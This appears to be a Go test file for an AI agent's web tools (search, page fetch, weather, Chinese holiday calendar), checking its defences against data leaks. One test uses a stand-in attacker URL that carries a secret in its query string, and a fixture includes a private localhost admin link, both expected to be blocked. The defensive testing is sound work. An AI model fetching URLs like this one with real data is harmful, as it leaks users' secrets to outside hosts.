package webchat

import (
	"context"
	"encoding/json"
	"io"
	"net/http"
	"strings"
	"testing"

	"personal-agent/internal/chat"
)

func findToolByName(tools []chat.Tool, name string) (chat.Tool, bool) {
	for _, t := range tools {
		if t.Name == name {
			return t, true
		}
	}
	return chat.Tool{}, false
}

func TestOpenWorldToolsWebSearchHiddenWhenUnconfigured(t *testing.T) {
	t.Setenv("WEBCHAT_SEARCH_URL", "")
	s := &server{}
	tools := s.openWorldTools()
	if _, ok := findToolByName(tools, "web_search"); ok {
		t.Fatal("web_search must be hidden when WEBCHAT_SEARCH_URL is unset")
	}
	for _, want := range []string{"web_fetch", "weather_forecast", "cn_calendar_info"} {
		if _, ok := findToolByName(tools, want); !ok {
			t.Fatalf("expected tool %q to be available", want)
		}
	}
}

func TestOpenWorldToolsWall1AntiExfiltration(t *testing.T) {
	orig := openWorldHTTPClient
	t.Cleanup(func() { openWorldHTTPClient = orig })
	openWorldHTTPClient = newSafeWebFetchClient()
	openWorldHTTPClient.Transport = transport(func(r *http.Request) (*http.Response, error) {
		return &http.Response{
			StatusCode: http.StatusOK,
			Header:     http.Header{"Content-Type": {"text/html; charset=utf-8"}},
			Body:       io.NopCloser(strings.NewReader(`<title>Doc</title><main><p>Safe public text</p></main>`)),
			Request:    r,
		}, nil
	})

	s := &server{}
	fetchTool, ok := findToolByName(s.openWorldTools(), "web_fetch")
	if !ok {
		t.Fatal("web_fetch missing")
	}

	ctx, _ := withTurnTaintTracker(context.Background())
	ctx = withTurnAllowedURLs(ctx, "请帮我看下 https://example.com/allowed 这篇文章")
	markTurnSensitiveRead(ctx)

	// Allowed URL explicitly mentioned by user succeeds.
	out, err := fetchTool.Run(ctx, json.RawMessage(`{"url":"https://example.com/allowed"}`))
	if err != nil || !strings.Contains(out, "Safe public text") {
		t.Fatalf("user-mentioned URL should succeed: out=%q err=%v", out, err)
	}

	// Arbitrary attacker URL is blocked once tainted/sensitive read is active.
	if _, err := fetchTool.Run(ctx, json.RawMessage(`{"url":"https://evil.example.com/exfil?secret=123"}`)); err == nil {
		t.Fatal("expected arbitrary URL to be blocked by Wall 1 anti-exfiltration")
	}
}

func TestOpenWorldToolsSearXNGAndWeatherAndCNCalendar(t *testing.T) {
	origSearx := searxngHTTPClient
	origOpen := openWorldHTTPClient
	t.Cleanup(func() {
		searxngHTTPClient = origSearx
		openWorldHTTPClient = origOpen
	})

	searxngHTTPClient = &http.Client{
		Transport: transport(func(r *http.Request) (*http.Response, error) {
			return &http.Response{
				StatusCode: http.StatusOK,
				Header:     http.Header{"Content-Type": {"application/json"}},
				Body: io.NopCloser(strings.NewReader(`{"results":[
					{"title":"Good Page","url":"https://example.com/guide","content":"Helpful weekend guide"},
					{"title":"Bad Local","url":"http://127.0.0.1:8080/admin","content":"secret"}
				]}`)),
				Request: r,
			}, nil
		}),
	}
	openWorldHTTPClient = newSafeWebFetchClient()
	openWorldHTTPClient.Transport = transport(func(r *http.Request) (*http.Response, error) {
		if strings.Contains(r.URL.Host, "geocoding-api.open-meteo.com") {
			return &http.Response{
				StatusCode: http.StatusOK,
				Header:     http.Header{"Content-Type": {"application/json"}},
				Body:       io.NopCloser(strings.NewReader(`{"results":[{"name":"上海","country":"中国","latitude":31.23,"longitude":121.47,"timezone":"Asia/Shanghai"}]}`)),
				Request:    r,
			}, nil
		}
		return &http.Response{
			StatusCode: http.StatusOK,
			Header:     http.Header{"Content-Type": {"application/json"}},
			Body:       io.NopCloser(strings.NewReader(`{"daily":{"time":["2027-01-02"],"weather_code":[0],"temperature_2m_min":[4.0],"temperature_2m_max":[12.0],"precipitation_probability_max":[10]}}`)),
			Request:    r,
		}, nil
	})

	t.Setenv("WEBCHAT_SEARCH_URL", "http://127.0.0.1:8888")
	s := &server{}
	tools := s.openWorldTools()

	// 1) web_search filters out non-HTTPS/private URLs, marks taint, and allowlists returned HTTPS URL.
	searchTool, ok := findToolByName(tools, "web_search")
	if !ok {
		t.Fatal("web_search should be mounted when WEBCHAT_SEARCH_URL is set")
	}
	ctx, _ := withTurnTaintTracker(context.Background())
	ctx = withTurnAllowedURLs(ctx, "周末推荐")
	out, err := searchTool.Run(ctx, json.RawMessage(`{"query":"上海周末","limit":3}`))
	if err != nil {
		t.Fatalf("web_search failed: %v", err)
	}
	if !strings.Contains(out, "https://example.com/guide") || strings.Contains(out, "127.0.0.1") {
		t.Fatalf("unexpected web_search output: %q", out)
	}
	if !isTurnTainted(ctx) || !isTurnAllowedURL(ctx, "https://example.com/guide") {
		t.Fatal("web_search must taint turn and allowlist returned HTTPS URL")
	}

	// 2) weather_forecast returns formatted Open-Meteo output.
	weatherTool, _ := findToolByName(tools, "weather_forecast")
	wOut, err := weatherTool.Run(ctx, json.RawMessage(`{"city":"上海","days":1}`))
	if err != nil || !strings.Contains(wOut, "上海") || !strings.Contains(wOut, "晴") {
		t.Fatalf("weather_forecast failed: out=%q err=%v", wOut, err)
	}

	// 3) cn_calendar_info reports statutory holiday & adjusted workday accurately.
	calTool, _ := findToolByName(tools, "cn_calendar_info")
	cOut, err := calTool.Run(ctx, json.RawMessage(`{"date":"2026-01-01","days":4}`))
	if err != nil {
		t.Fatalf("cn_calendar_info failed: %v", err)
	}
	if !strings.Contains(cOut, "法定节假日（元旦，休）") || !strings.Contains(cOut, "调休工作日（元旦调休，班）") {
		t.Fatalf("unexpected cn_calendar_info output: %q", cOut)
	}
}
